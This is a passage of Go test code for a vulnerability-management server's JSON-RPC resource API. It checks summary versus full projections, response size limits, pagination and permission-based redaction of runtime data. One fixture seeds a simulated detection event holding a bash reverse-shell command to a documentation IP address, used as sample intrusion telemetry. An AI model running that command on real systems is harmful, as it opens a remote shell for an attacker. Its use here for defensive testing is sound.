	if err := json.Unmarshal([]byte(text), &body); err != nil {
		t.Fatalf("decode full proofs resource: %v", err)
	}
	if len(body.Proofs) != 1 || len(body.Envelopes) != 1 {
		t.Fatalf("full-category proofs = %d, envelopes = %d, want 1 each", len(body.Proofs), len(body.Envelopes))
	}
}

func TestResourceEvidenceSummaryAndFullProjection(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	seedCasesWithFindings(t, st, ws, "hst_sumfull", []string{"case_sumfull"}, map[string][]models.Finding{
		"case_sumfull": {{
			ID: "fnd_sumfull", Category: models.CategoryExposure, RuleID: "rule.sumfull",
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen, Title: "Summary title",
			Description: "SECRET-DESCRIPTION", Remediation: "SECRET-REMEDIATION", RemediationCmd: "SECRET-REMEDIATION-CMD",
			CVEIDs: []string{"CVE-2026-1111"}, Evidence: map[string]any{"detail": "SECRET-EVIDENCE"},
		}},
	})
	c, err := st.GetCase(ctx, ws, "case_sumfull")
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	predicateVersion := 1
	predJSON, err := json.Marshal(models.FrozenPredicateSet{
		Version: 1, CaseKind: models.CaseKindPackage,
		Predicates: []models.FrozenPredicate{{ID: "pred_sumfull", Family: "package", FindingID: "fnd_sumfull", RuleID: "rule.sumfull"}},
	})
	if err != nil {
		t.Fatalf("marshal predicates: %v", err)
	}
	nowMs := time.Now().UTC().UnixMilli()
	if _, err := st.RecordCaseChange(ctx, store.RecordCaseChangeParams{
		WorkspaceID: ws, CaseID: c.ID, ExpectedCaseVersion: c.Version, NowMs: nowMs,
		Change: models.CaseChange{
			ID: "chg_sumfull", IdempotencyKey: "idem-sumfull", RequestHash: fixtureHash("req-sumfull"),
			Kind: models.CaseChangeKindCommit, RepositoryRef: "github.com/acme/app", ChangeRef: "main",
			CommitDigest: "sha1:" + strings.Repeat("b", 40), Phase: models.CaseChangePhaseProposed,
			ActorKind: "user", ActorID: "alice", CreatedMs: nowMs,
			PredicateVersion: &predicateVersion, PredicatesJSON: string(predJSON),
		},
	}); err != nil {
		t.Fatalf("RecordCaseChange: %v", err)
	}
	token := createKey(t, a, "sumfull", models.PermFindingsRead, models.PermHostsRead)
	summaryRec := evRequest(t, s, token, "resources/read", map[string]any{
		"uri": "vulnfrog://cases/case_sumfull/evidence", "detail": "summary",
	}, nil)
	summaryText := readResourceText(t, evResultMap(t, summaryRec))
	var summary map[string]any
	if err := json.Unmarshal([]byte(summaryText), &summary); err != nil {
		t.Fatalf("decode summary: %v", err)
	}
	if summary["detail"] != "summary" || summary["compact"] != true {
		t.Fatalf("summary mode = %+v", summary)
	}
	active := asSlice(t, summary["active_findings"])
	if len(active) != 1 {
		t.Fatalf("summary active findings = %d, want 1", len(active))
	}
	sf := asMap(t, active[0])
	for _, key := range []string{"id", "rule_id", "category", "severity", "status", "title", "cve_ids"} {
		if _, ok := sf[key]; !ok {
			t.Fatalf("summary finding missing %q: %+v", key, sf)
		}
	}
	if len(sf) != 7 {
		t.Fatalf("summary finding keys = %+v, want exactly 7 fields", sf)
	}
	changes := asSlice(t, summary["changes"])
	if len(changes) != 1 {
		t.Fatalf("summary changes = %+v, want 1", changes)
	}
	ch := asMap(t, changes[0])
	for _, key := range []string{"id", "kind", "phase", "repository_ref", "change_ref", "commit_digest", "predicate_count"} {
		if _, ok := ch[key]; !ok {
			t.Fatalf("summary change missing %q: %+v", key, ch)
		}
	}
	if len(ch) != 7 || ch["predicate_count"] != float64(1) {
		t.Fatalf("summary change = %+v, want 7 fields with predicate_count=1", ch)
	}
	if _, ok := summary["frozen_predicates"]; ok {
		t.Fatalf("summary included frozen_predicates: %+v", summary)
	}
	if _, ok := summary["host_state"]; ok {
		t.Fatalf("summary included host_state: %+v", summary)
	}
	for _, secret := range []string{"SECRET-DESCRIPTION", "SECRET-REMEDIATION", "SECRET-EVIDENCE", "pred_sumfull"} {
		if strings.Contains(summaryText, secret) {
			t.Fatalf("summary leaked %q: %s", secret, summaryText)
		}
	}

	full := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read", map[string]any{
		"uri": "vulnfrog://cases/case_sumfull/evidence", "detail": "full",
	}, nil)))
	if full["detail"] != "full" || full["compact"] != false {
		t.Fatalf("full mode = %+v", full)
	}
	ff := asMap(t, asSlice(t, full["active_findings"])[0])
	if ff["description"] != "SECRET-DESCRIPTION" || ff["remediation"] != "SECRET-REMEDIATION" || ff["remediation_cmd"] != "SECRET-REMEDIATION-CMD" {
		t.Fatalf("full finding = %+v", ff)
	}
	if ev := asMap(t, ff["evidence"]); ev["detail"] != "SECRET-EVIDENCE" {
		t.Fatalf("full finding evidence = %+v", ff["evidence"])
	}
	fc := asMap(t, asSlice(t, full["changes"])[0])
	if preds := asSlice(t, fc["predicates"]); len(preds) != 1 || fc["predicate_set_version"] != float64(1) {
		t.Fatalf("full change predicates = %+v", fc)
	}
	if frozen := asSlice(t, full["frozen_predicates"]); len(frozen) != 1 {
		t.Fatalf("full frozen predicates = %+v", full["frozen_predicates"])
	}
	if _, ok := full["host"]; !ok {
		t.Fatalf("full missing host: %+v", full)
	}
	if _, ok := full["host_state"]; !ok {
		t.Fatalf("full missing host_state: %+v", full)
	}
}

func TestResourceProofsSummaryAndFullProjection(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	fx := createVerifiedProofFixture(t, st, models.DefaultWorkspaceID, "hst_proof_summary", "case_proof_summary", []proofFixtureFinding{
		{id: "fnd_proof_summary", category: models.CategoryCVE},
	})
	token := createKey(t, a, "proofs-summary", models.PermComplianceExport, models.PermFindingsRead)
	summaryRec := evRequest(t, s, token, "resources/read", map[string]any{
		"uri": "vulnfrog://cases/case_proof_summary/proofs",
	}, nil)
	summaryText := readResourceText(t, evResultMap(t, summaryRec))
	var summary map[string]any
	if err := json.Unmarshal([]byte(summaryText), &summary); err != nil {
		t.Fatalf("decode summary proofs: %v", err)
	}
	if summary["detail"] != "summary" || summary["compact"] != true {
		t.Fatalf("summary proofs mode = %+v", summary)
	}
	if _, ok := summary["envelopes"]; ok {
		t.Fatalf("summary proofs included envelopes: %+v", summary)
	}
	proofList := asSlice(t, summary["proofs"])
	if len(proofList) != 1 {
		t.Fatalf("summary proofs = %+v", proofList)
	}
	sp := asMap(t, proofList[0])
	for _, key := range []string{"id", "case_id", "change_id", "snapshot_id", "verified_ms", "observed_ms", "payload_hash", "signing_key_id", "governance_seq", "governance_entry_hash"} {
		if _, ok := sp[key]; !ok {
			t.Fatalf("summary proof missing %q: %+v", key, sp)
		}
	}
	if len(sp) != 10 || sp["id"] != fx.proof.ID {
		t.Fatalf("summary proof = %+v", sp)
	}
	for _, forbidden := range []string{"payload_json", "signature_b64", "envelopes", "governance_receipt"} {
		if strings.Contains(summaryText, forbidden) {
			t.Fatalf("summary proofs leaked %q: %s", forbidden, summaryText)
		}
	}

	full := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read", map[string]any{
		"uri": "vulnfrog://cases/case_proof_summary/proofs", "detail": "full",
	}, nil)))
	if full["detail"] != "full" || full["compact"] != false {
		t.Fatalf("full proofs mode = %+v", full)
	}
	fp := asMap(t, asSlice(t, full["proofs"])[0])
	if fp["payload_json"] == "" || fp["signature_b64"] == "" {
		t.Fatalf("full proof missing heavy fields: %+v", fp)
	}
	if envs := asSlice(t, full["envelopes"]); len(envs) != 1 {
		t.Fatalf("full envelopes = %+v", full["envelopes"])
	}
}

func TestResourceRead512KiBExactBoundary(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)
	seedCasesWithFindings(t, st, ws, "hst_boundary", []string{"case_boundary"}, map[string][]models.Finding{
		"case_boundary": {{ID: "fnd_boundary", Category: models.CategoryExposure, Description: "seed"}},
	})
	finding, err := st.GetFinding(ctx, ws, "fnd_boundary")
	if err != nil {
		t.Fatalf("GetFinding: %v", err)
	}
	finding.Description = "seed"
	if _, err := st.UpsertFindings(ctx, ws, "hst_boundary", []models.Finding{*finding}, now); err != nil {
		t.Fatalf("UpsertFindings: %v", err)
	}
	finding, err = st.GetFinding(ctx, ws, "fnd_boundary")
	if err != nil {
		t.Fatalf("GetFinding: %v", err)
	}
	token := createKey(t, a, "boundary-reader", models.PermFindingsRead)
	rawBody := `{"jsonrpc":"2.0","id":"bound\"id","method":"resources/read","params":{"uri":"vulnfrog://cases/case_boundary/evidence","detail":"full"}}`
	rec := evRawRequest(t, s, token, rawBody, nil)
	if rec.Code != http.StatusOK || strings.Contains(rec.Body.String(), `"error"`) {
		t.Fatalf("baseline response status=%d body=%s", rec.Code, rec.Body.String())
	}
	baseLen := rec.Body.Len()
	if baseLen >= maxResourceResponseBytes {
		t.Fatalf("baseline response length = %d, want < %d", baseLen, maxResourceResponseBytes)
	}
	updated := *finding
	updated.Description = finding.Description + strings.Repeat("x", maxResourceResponseBytes-baseLen)
	if _, err := st.UpsertFindings(ctx, ws, "hst_boundary", []models.Finding{updated}, now); err != nil {
		t.Fatalf("UpsertFindings(exact): %v", err)
	}
	rec = evRawRequest(t, s, token, rawBody, nil)
	if rec.Code != http.StatusOK || strings.Contains(rec.Body.String(), `"error"`) {
		t.Fatalf("exact boundary response status=%d body=%s", rec.Code, rec.Body.String())
	}
	if rec.Body.Len() != maxResourceResponseBytes {
		t.Fatalf("exact boundary response length = %d, want %d", rec.Body.Len(), maxResourceResponseBytes)
	}
	if !bytes.HasSuffix(rec.Body.Bytes(), []byte("\n")) {
		t.Fatal("exact boundary response missing trailing newline")
	}
	updated.Description += "y"
	if _, err := st.UpsertFindings(ctx, ws, "hst_boundary", []models.Finding{updated}, now); err != nil {
		t.Fatalf("UpsertFindings(over): %v", err)
	}
	evExpectError(t, evRawRequest(t, s, token, rawBody, nil),
		errCodeLimitExceeded, "resource response exceeds 512 KiB limit; narrow scope or use REST export")
}

type incrementalListStore struct {
	store.Store
	maxCaseLimit   int
	hostsPageCalls int
	fullHostsCalls int
}

func (s *incrementalListStore) ListCases(ctx context.Context, workspaceID string, filter store.CaseFilter) ([]models.Case, error) {
	if filter.Limit > s.maxCaseLimit {
		s.maxCaseLimit = filter.Limit
	}
	return s.Store.ListCases(ctx, workspaceID, filter)
}

func (s *incrementalListStore) ListHostsPage(ctx context.Context, workspaceID, afterHostID string, limit int) ([]models.Host, error) {
	s.hostsPageCalls++
	return s.Store.ListHostsPage(ctx, workspaceID, afterHostID, limit)
}

func (s *incrementalListStore) ListHosts(ctx context.Context, workspaceID string) ([]models.Host, error) {
	s.fullHostsCalls++
	return s.Store.ListHosts(ctx, workspaceID)
}

func TestResourceListIncrementalPaginationAcrossSections(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	const caseCount = 5
	caseIDs := make([]string, 0, caseCount)
	findings := make(map[string][]models.Finding, caseCount)
	for i := 0; i < caseCount; i++ {
		id := fmt.Sprintf("case_inc_%02d", i)
		caseIDs = append(caseIDs, id)
		findings[id] = []models.Finding{{ID: "fnd_" + id, Category: models.CategoryExposure}}
	}
	seedCasesWithFindings(t, st, ws, "hst_inc_00", caseIDs, findings)
	for _, hostID := range []string{"hst_inc_01", "hst_inc_02", "hst_inc_03"} {
		if err := st.UpsertHost(ctx, models.Host{
			ID: hostID, WorkspaceID: ws, Hostname: hostID, Status: models.HostStatusOnline,
			Revision: 1, LastHeartbeatAt: time.Now().UTC(), CreatedAt: time.Now().UTC(),
		}); err != nil {
			t.Fatalf("UpsertHost(%s): %v", hostID, err)
		}
	}
	counting := &incrementalListStore{Store: st}
	s.store = counting
	token := createKey(t, a, "incremental-lister", models.PermFindingsRead, models.PermComplianceExport, models.PermHostsRead)

	seen := map[string]bool{}
	cursor := ""
	pages := 0
	for {
		params := map[string]any{"limit": 3}
		if cursor != "" {
			params["cursor"] = cursor
		}
		page := evResultMap(t, evRequest(t, s, token, "resources/list", params, nil))
		for _, raw := range asSlice(t, page["resources"]) {
			uri := asMap(t, raw)["uri"].(string)
			if seen[uri] {
				t.Fatalf("duplicate resource %q across pages", uri)
			}
			seen[uri] = true
		}
		pages++
		cursor, _ = page["nextCursor"].(string)
		if cursor == "" {
			break
		}
		if pages > 20 {
			t.Fatalf("pagination did not terminate after %d pages (seen=%d)", pages, len(seen))
		}
	}
	var want []string
	for _, caseID := range caseIDs {
		want = append(want, "vulnfrog://cases/"+caseID, "vulnfrog://cases/"+caseID+"/evidence", "vulnfrog://cases/"+caseID+"/proofs")
	}
	for _, hostID := range []string{"hst_inc_00", "hst_inc_01", "hst_inc_02", "hst_inc_03"} {
		want = append(want, "vulnfrog://hosts/"+hostID+"/risk")
	}
	want = append(want, "vulnfrog://crypto/cbom")
	if len(seen) != len(want) {
		t.Fatalf("paginated resources = %d, want %d (seen=%v)", len(seen), len(want), seen)
	}
	for _, uri := range want {
		if !seen[uri] {
			t.Fatalf("missing resource %q in paginated results", uri)
		}
	}
	if pages != 7 {
		t.Fatalf("pages = %d, want 7", pages)
	}
	if counting.maxCaseLimit > 4 || counting.maxCaseLimit == 0 {
		t.Fatalf("ListCases max limit = %d, want small incremental batch <= 4", counting.maxCaseLimit)
	}
	if counting.hostsPageCalls == 0 || counting.fullHostsCalls != 0 {
		t.Fatalf("host pagination calls: page=%d full=%d, want page>0 full=0", counting.hostsPageCalls, counting.fullHostsCalls)
	}
}

func seedRuntimeProjectionFixture(t *testing.T, st store.Store, ls logstore.LogStore) models.Host {
	t.Helper()
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)
	host := models.Host{
		ID: "hst_rtproj", WorkspaceID: ws, Hostname: "rtproj", OS: "linux",
		Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("UpsertHost: %v", err)
	}
	reports := map[string]models.CollectorReport{}
	for _, name := range []string{"loaded_libraries", "packages", "ports", "firewall", "processes"} {
		reports[name] = models.CollectorReport{
			Status: models.CollectorStatusComplete, Authoritative: true, CoverageVersion: 1, CollectedAt: now,
		}
	}
	snap := models.Snapshot{
		ID: "snap_rtproj", WorkspaceID: ws, HostID: host.ID, CollectedAt: now, CreatedAt: now,
		Facts: models.SnapshotFacts{
			Host:      models.HostMetadata{Hostname: host.Hostname, OS: "linux"},
			Ports:     []models.ListeningSocket{{Protocol: "tcp", BindAddress: "0.0.0.0", Port: 6379, PID: 100, Process: "redis-server", User: "redis", Public: true}},
			Firewall:  models.FirewallPosture{Backend: "ufw", Active: false, DefaultInbound: "allow"},
			Processes: []models.ProcessInfo{{PID: 100, Comm: "bash", Args: "/usr/bin/bash"}},
			Packages: []models.PackageInfo{
				{Name: "redis-server", Version: "7.0.15", Arch: "amd64", Ecosystem: "Ubuntu", Manager: "dpkg"},
				{Name: "openssl", Version: "3.5.1", Arch: "amd64", Ecosystem: "deb", Manager: "dpkg"},
			},
			LoadedLibraries: []models.LoadedLibrary{
				{PID: 100, ProcessStart: 1, PackageName: "redis-server", Version: "7.0.15", Architecture: "amd64", Provenance: "dpkg_owner"},
				{PID: 100, ProcessStart: 1, PackageName: "openssl", Version: "3.5.1", Architecture: "amd64", Provenance: "dpkg_owner"},
			},
			RuntimeSensor: &models.RuntimeSensorStatus{Enabled: true, Active: true, Mode: models.RuntimeModeCoreEBPF},
			Compliance: &models.CompliancePosture{
				FIPSEnabled:      true,
				SSHKexAlgorithms: []string{"curve25519-sha256", "mlkem768x25519-sha256"},
			},
			TLSCerts: []models.TLSCertInfo{{
				Source: "tcp/0.0.0.0:443", Target: "rtproj:443",
				Subject: "CN=rtproj.example", Issuer: "CN=rtproj.example",
				NotBefore: now.Add(-24 * time.Hour), NotAfter: now.Add(90 * 24 * time.Hour),
				SelfSigned: true, TLSVersion: "TLS1.3", CipherSuite: "TLS_AES_256_GCM_SHA384",
				KeyExchange: "x25519", PublicKeyAlgo: "ecdsa", PublicKeyBits: 256, SignatureAlgo: "ecdsa-with-SHA256",
			}},
			CollectorReports: reports,
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("CreateSnapshot: %v", err)
	}
	host.LatestSnapshotID = snap.ID
	host.LastSnapshotAt = &snap.CollectedAt
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("UpsertHost latest: %v", err)
	}
	finding := models.Finding{
		ID: "fnd_rtproj", WorkspaceID: ws, HostID: host.ID, Hostname: host.Hostname,
		Fingerprint: "fnd_rtproj", RuleID: analyzer.RuleCVEPackage, Category: models.CategoryCVE,
		Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
		Title: "Vulnerable redis-server", Description: "A public service runs a vulnerable package.",
		Remediation: "Upgrade redis-server.", Service: "redis-server", Port: 6379,
		CVEIDs:      []string{"CVE-2024-3094"},
		Evidence:    map[string]any{"package": "redis-server", "version": "7.0.15", "arch": "amd64", "exposed": true},
		FirstSeenAt: now, LastSeenAt: now,
	}
	if _, err := st.ReplaceHostFindings(ctx, ws, host.ID, []models.Finding{finding}, now); err != nil {
		t.Fatalf("ReplaceHostFindings: %v", err)
	}
	if ls != nil {
		event := runtimeDetection(ws, host.ID, host.Hostname, "rt_rtproj", models.RuntimeKindExec,
			"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.90/4444 0>&1", now.Add(-5*time.Minute))
		if err := ls.Append(ctx, ws, []models.SecurityLogEvent{ebpf.EventToLogEvent(event)}); err != nil {
			t.Fatalf("append runtime event: %v", err)
		}
	}
	return host
}

func hasRuntimeReachabilityLeak(value any) bool {
	switch v := value.(type) {
	case map[string]any:
		for key, child := range v {
			if key == "evidence_hashes" {
				if hashes, ok := child.([]any); ok && len(hashes) > 0 {
					return true
				}
			}
			if key == "highest_stage" && child == models.ReachabilityStageRuntimeSignal {
				return true
			}
			if key == "reasons" {
				if reasons, ok := child.([]any); ok {
					for _, raw := range reasons {
						if reason, ok := raw.(string); ok && strings.Contains(strings.ToLower(reason), "runtime") {
							return true
						}
					}
				}
			}
			if key == "kind" && (child == models.AttackPathActiveIntrusion || child == models.GraphNodeRuntimeSignal) {
				return true
			}
			if hasRuntimeReachabilityLeak(child) {
				return true
			}
		}
	case []any:
		for _, child := range v {
			if hasRuntimeReachabilityLeak(child) {
				return true
			}
		}
	}
	return false
}

func assertRuntimeReachabilityPreserved(t *testing.T, value any, path string) {
	t.Helper()
	raw, err := json.Marshal(value)
	if err != nil {
		t.Fatalf("%s marshal: %v", path, err)
	}
	text := string(raw)
	if !strings.Contains(text, `"highest_stage":"runtime_signal"`) {
		t.Fatalf("%s missing runtime_signal reachability: %s", path, text)
	}
	if !strings.Contains(text, `"runtime_signal_correlated"`) {
		t.Fatalf("%s missing runtime_signal_correlated reason: %s", path, text)
	}
	if !strings.Contains(text, `"evidence_hashes"`) {
		t.Fatalf("%s missing evidence_hashes: %s", path, text)
	}
	if !strings.Contains(text, models.AttackPathActiveIntrusion) {
		t.Fatalf("%s missing active intrusion path: %s", path, text)
	}
	if !strings.Contains(text, models.GraphNodeRuntimeSignal) {
		t.Fatalf("%s missing runtime signal node: %s", path, text)
	}
}

func collectReachabilityDecisions(value any) []map[string]any {
	var out []map[string]any
	var walk func(any)
	walk = func(v any) {
		switch t := v.(type) {
		case map[string]any:
			if _, hasState := t["state"]; hasState {
				if _, hasCoverage := t["coverage"]; hasCoverage {
					if _, hasVersion := t["verdict_version"]; hasVersion {
						out = append(out, t)
					}
				}
			}
			for _, child := range t {
				walk(child)
			}
		case []any:
			for _, child := range t {
				walk(child)
			}
		}
	}
	walk(value)
	return out
}

func assertNoRuntimeReachabilityUnknown(t *testing.T, value any, path string) {
	t.Helper()
	decisions := collectReachabilityDecisions(value)
	if len(decisions) == 0 {
		t.Fatalf("%s returned no reachability decisions: %+v", path, value)
	}
	for _, decision := range decisions {
		if decision["state"] != string(models.Unknown) {
			t.Fatalf("%s no-runtime state = %v, want unknown (coverage=%v reasons=%v)", path, decision["state"], decision["coverage"], decision["reasons"])
		}
		if decision["coverage"] != models.ReachabilityCoverageUnavailable {
			t.Fatalf("%s no-runtime coverage = %v, want unavailable: %+v", path, decision["coverage"], decision)
		}
	}
}

func assertRuntimeReachabilityLoaded(t *testing.T, value any, path string) {
	t.Helper()
	decisions := collectReachabilityDecisions(value)
	if len(decisions) == 0 {
		t.Fatalf("%s returned no reachability decisions: %+v", path, value)
	}
	for _, decision := range decisions {
		if decision["state"] != string(models.Reachable) {
			continue
		}
		stage, _ := decision["highest_stage"].(string)
		if stage == "" || stage == models.ReachabilityStageDeclared || stage == models.ReachabilityStagePresent {
			t.Fatalf("%s runtime reachability stage = %q, want loaded or later: %+v", path, stage, decision)
		}
		if !containsValue(asStrings(t, decision["reasons"]), "verified_loaded_library") {
			t.Fatalf("%s runtime reachability reasons = %v, want verified_loaded_library", path, decision["reasons"])
		}
		return
	}
	t.Fatalf("%s found no reachable decision with runtime:read: %+v", path, decisions)
}

func TestRuntimeRedactedToolAndResourceProjection(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ls.Close() })
	s, st, a := newTestServerWithLogStore(t, ls)
	host := seedRuntimeProjectionFixture(t, st, ls)

	noRuntime := createKey(t, a, "no-runtime", models.PermHostsRead, models.PermFindingsRead)
	withRuntime := createKey(t, a, "with-runtime", models.PermHostsRead, models.PermFindingsRead, models.PermRuntimeRead)
	attackNoRuntime := createKey(t, a, "paths-no-runtime", models.PermFindingsRead)
	attackWithRuntime := createKey(t, a, "paths-with-runtime", models.PermFindingsRead, models.PermRuntimeRead)

	// get_attack_paths
	result, text, isErr := callTool(t, s, attackNoRuntime, "get_attack_paths", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("get_attack_paths no runtime error: %s", text)
	}
	if hasRuntimeReachabilityLeak(result) {
		t.Fatalf("get_attack_paths leaked runtime path/reachability without runtime:read: %+v", result)
	}
	assertNoRuntimeReachabilityUnknown(t, result, "get_attack_paths")
	if paths := asSlice(t, result["paths"]); len(paths) == 0 {
		t.Fatalf("get_attack_paths no runtime returned no non-runtime paths: %+v", result)
	}
	result, text, isErr = callTool(t, s, attackWithRuntime, "get_attack_paths", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("get_attack_paths runtime error: %s", text)
	}
	assertRuntimeReachabilityPreserved(t, result, "get_attack_paths")
	assertRuntimeReachabilityLoaded(t, result, "get_attack_paths")

	// explain_host_risk
	result, text, isErr = callTool(t, s, noRuntime, "explain_host_risk", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("explain_host_risk no runtime error: %s", text)
	}
	if hasRuntimeReachabilityLeak(result) {
		t.Fatalf("explain_host_risk leaked runtime path/reachability without runtime:read: %+v", result)
	}
	assertNoRuntimeReachabilityUnknown(t, result, "explain_host_risk")
	result, text, isErr = callTool(t, s, withRuntime, "explain_host_risk", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("explain_host_risk runtime error: %s", text)
	}
	assertRuntimeReachabilityPreserved(t, result, "explain_host_risk")
	assertRuntimeReachabilityLoaded(t, result, "explain_host_risk")

	// vulnfrog://hosts/{id}/risk
	result = readResourceContent(t, evResultMap(t, evRequest(t, s, noRuntime, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/" + host.ID + "/risk"}, nil)))
	if hasRuntimeReachabilityLeak(result) {
		t.Fatalf("host risk resource leaked runtime path/reachability without runtime:read: %+v", result)
	}
	assertNoRuntimeReachabilityUnknown(t, result, "host risk resource")
	result = readResourceContent(t, evResultMap(t, evRequest(t, s, withRuntime, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/" + host.ID + "/risk"}, nil)))
	assertRuntimeReachabilityPreserved(t, result, "host risk resource")
	assertRuntimeReachabilityLoaded(t, result, "host risk resource")

	// assess_cve
	result, text, isErr = callTool(t, s, noRuntime, "assess_cve", map[string]any{"package": "openssl", "version_lt": "4.0"})
	if isErr {
		t.Fatalf("assess_cve no runtime error: %s", text)
	}
	hostResult := findTriageHost(t, result, host.ID)
	noRuntimeReach := asMap(t, hostResult["reachability"])
	if noRuntimeReach["state"] != string(models.Unknown) || noRuntimeReach["state"] == string(models.NotObserved) {
		t.Fatalf("assess_cve no runtime reachability state = %v, want unknown (never not_observed): %+v", noRuntimeReach["state"], noRuntimeReach)
	}
	if noRuntimeReach["coverage"] != models.ReachabilityCoverageUnavailable {
		t.Fatalf("assess_cve no runtime coverage = %v, want unavailable: %+v", noRuntimeReach["coverage"], noRuntimeReach)
	}
	if hashes, _ := noRuntimeReach["evidence_hashes"].([]any); len(hashes) != 0 {
		t.Fatalf("assess_cve no runtime leaked evidence hashes: %+v", noRuntimeReach)
	}
	result, text, isErr = callTool(t, s, withRuntime, "assess_cve", map[string]any{"package": "openssl", "version_lt": "4.0"})
	if isErr {
		t.Fatalf("assess_cve runtime error: %s", text)
	}
	hostResult = findTriageHost(t, result, host.ID)
	runtimeReach := asMap(t, hostResult["reachability"])
	if runtimeReach["state"] != string(models.Reachable) {
		t.Fatalf("assess_cve runtime reachability = %+v, want reachable", runtimeReach)
	}
	if stage, _ := runtimeReach["highest_stage"].(string); stage == "" || stage == models.ReachabilityStageDeclared || stage == models.ReachabilityStagePresent {
		t.Fatalf("assess_cve runtime highest_stage = %q, want loaded or later: %+v", stage, runtimeReach)
	}
	if !containsValue(asStrings(t, runtimeReach["reasons"]), "verified_loaded_library") {
		t.Fatalf("assess_cve runtime reasons = %v, want verified_loaded_library", runtimeReach["reasons"])
	}
	if hashes, _ := runtimeReach["evidence_hashes"].([]any); len(hashes) == 0 {
		t.Fatalf("assess_cve runtime reachability missing evidence hashes: %+v", runtimeReach)
	}
}

func findTriageHost(t *testing.T, result map[string]any, hostID string) map[string]any {
	t.Helper()
	for _, raw := range asSlice(t, result["hosts"]) {
		entry := asMap(t, raw)
		if entry["host_id"] == hostID {
			return entry
		}
	}
	t.Fatalf("host %s missing from triage response: %+v", hostID, result)
	return nil
}

func TestCryptoCBOMResourceProjectionAndCaseTokenDenied(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host := seedRuntimeProjectionFixture(t, st, nil)
	seedCaseResourceFixture(t, st, models.DefaultWorkspaceID, host.ID, "case_cbom", "fnd_cbom_case", models.CategoryExposure)

	basePerms := []string{models.PermComplianceExport, models.PermHostsRead, models.PermFindingsRead, models.PermComplianceRead}
	noRuntime := createKey(t, a, "cbom-no-runtime", basePerms...)
	withRuntime := createKey(t, a, "cbom-with-runtime", append(append([]string{}, basePerms...), models.PermRuntimeRead)...)
	minimum := createKey(t, a, "cbom-minimum", models.PermComplianceExport, models.PermHostsRead)

	readCBOM := func(token string) (string, compliance.CBOMDocument) {
		t.Helper()
		result := evResultMap(t, evRequest(t, s, token, "resources/read",
			map[string]any{"uri": "vulnfrog://crypto/cbom"}, nil))
		contents := asSlice(t, result["contents"])
		if len(contents) != 1 {
			t.Fatalf("cbom contents = %d, want 1", len(contents))
		}
		entry := asMap(t, contents[0])
		mime, _ := entry["mimeType"].(string)
		text, _ := entry["text"].(string)
		var doc compliance.CBOMDocument
		if err := json.Unmarshal([]byte(text), &doc); err != nil {
			t.Fatalf("decode cbom: %v", err)
		}
		return mime, doc
	}
	hasLoadedComponent := func(doc compliance.CBOMDocument) bool {
		for _, comp := range doc.Components {
			for _, prop := range comp.Properties {
				if prop.Name == "vulnfrog:evidence_basis" && prop.Value == "loaded" {
					return true
				}
			}
		}
		return false
	}
	hasCertificateComponent := func(doc compliance.CBOMDocument) bool {
		for _, comp := range doc.Components {
			if comp.CryptoProperties != nil && comp.CryptoProperties.AssetType == "certificate" {
				return true
			}
		}
		return false
	}
	hasInstalledLibrary := func(doc compliance.CBOMDocument) bool {
		for _, comp := range doc.Components {
			if comp.Type != "library" {
				continue
			}
			for _, prop := range comp.Properties {
				if prop.Name == "vulnfrog:evidence_basis" && prop.Value == "installed" {
					return true
				}
			}
		}
		return false
	}
	hasSSHProtocol := func(doc compliance.CBOMDocument) bool {
		for _, comp := range doc.Components {
			if comp.CryptoProperties != nil && comp.CryptoProperties.ProtocolProperties != nil &&
				comp.CryptoProperties.ProtocolProperties.Type == "ssh" {
				return true
			}
		}
		return false
	}

	mime, doc := readCBOM(noRuntime)
	if mime != compliance.CBOMMediaType {
		t.Fatalf("cbom mimeType = %q, want %q", mime, compliance.CBOMMediaType)
	}
	if doc.BOMFormat != "CycloneDX" || doc.SpecVersion != "1.6" || doc.Components == nil {
		t.Fatalf("cbom document = format %q spec %q components %v", doc.BOMFormat, doc.SpecVersion, doc.Components)
	}
	if hasLoadedComponent(doc) {
		t.Fatalf("cbom without runtime:read leaked loaded library components: %+v", doc.Components)
	}
	if len(doc.Components) == 0 {
		t.Fatalf("cbom without runtime:read missing installed components: %+v", doc)
	}

	mime, doc = readCBOM(withRuntime)
	if mime != compliance.CBOMMediaType {
		t.Fatalf("cbom runtime mimeType = %q, want %q", mime, compliance.CBOMMediaType)
	}
	if !hasLoadedComponent(doc) {
		t.Fatalf("cbom with runtime:read missing loaded library components: %+v", doc.Components)
	}

	mime, doc = readCBOM(minimum)
	if mime != compliance.CBOMMediaType {
		t.Fatalf("cbom minimum mimeType = %q, want %q", mime, compliance.CBOMMediaType)
	}
	if !hasCertificateComponent(doc) {
		t.Fatalf("cbom minimum-permission missing TLS certificate components: %+v", doc.Components)
	}
	if !hasInstalledLibrary(doc) {
		t.Fatalf("cbom minimum-permission missing installed library components: %+v", doc.Components)
	}
